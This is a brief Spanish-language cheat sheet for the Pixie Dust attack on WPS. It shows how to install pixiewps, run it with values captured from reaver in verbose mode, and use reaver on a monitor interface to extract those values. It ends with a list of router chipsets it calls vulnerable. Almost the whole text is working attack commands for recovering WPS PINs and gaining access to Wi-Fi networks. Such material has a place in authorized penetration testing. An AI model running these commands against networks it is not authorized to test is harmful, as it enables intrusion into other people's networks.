# pixiewps — Pixie Dust Standalone

Alternativa cuando reaver -K no funciona. Requiere valores obtenidos manualmente.

```bash
# Instalar
apt install pixiewps
# o: git clone https://github.com/wiire-a/pixiewps && make && make install

# Uso (con valores capturados de reaver verbose)
pixiewps -e [PKE] -r [PKR] -s [E-HASH1] -z [E-HASH2] -a [AUTHKEY] -n [E-NONCE]

# Tipicamente se usa reaver para capturar los valores:
reaver -i wlan0mon -b [BSSID] -vv -S   # modo extraccion de valores
# Luego pixiewps con los valores extraidos
```

## Chipsets Vulnerables a Pixie Dust
```
Ralink:     RT5370, RT3070, MT7620
Broadcom:   BCM4325, BCM4329 (algunas versiones)
Realtek:    RTL8188 (algunas versiones)
MediaTek:   varios modelos
```
